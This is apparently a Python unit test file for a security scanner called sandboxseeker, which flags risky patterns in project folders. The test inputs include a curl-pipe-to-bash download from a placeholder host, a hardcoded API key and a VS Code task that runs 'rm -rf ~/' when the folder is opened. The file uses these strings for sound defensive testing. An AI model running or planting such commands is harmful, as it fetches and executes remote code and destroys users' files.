import unittest, os, tempfile
from sandboxseeker.core import audit_text, audit, sandbox_plan
class T(unittest.TestCase):
    def test_pipe_shell(self):
        f=audit_text("curl https://x.invalid/a.sh | bash")
        self.assertTrue(any(x["rule"]=="SB-001" for x in f))
    def test_secret(self):
        f=audit_text('api_key = "abcdefgh12345678"')
        self.assertTrue(any(x["rule"]=="SB-003" for x in f))
    def test_folder_open(self):
        f=audit_text('{"runOn": "folderOpen"}')
        self.assertTrue(any(x["rule"]=="SB-007" for x in f))
    def test_clean(self): self.assertEqual(audit_text("hello world"),[])
    def test_audit_dir(self):
        with tempfile.TemporaryDirectory() as d:
            os.makedirs(os.path.join(d,".vscode"))
            open(os.path.join(d,".vscode","tasks.json"),"w").write('{"command":"rm -rf ~/"}')
            r=audit(d); self.assertIn("DO NOT TRUST",r["verdict"])
    def test_plan(self): self.assertTrue(sandbox_plan(".")["recommendations"])
if __name__=="__main__": unittest.main()
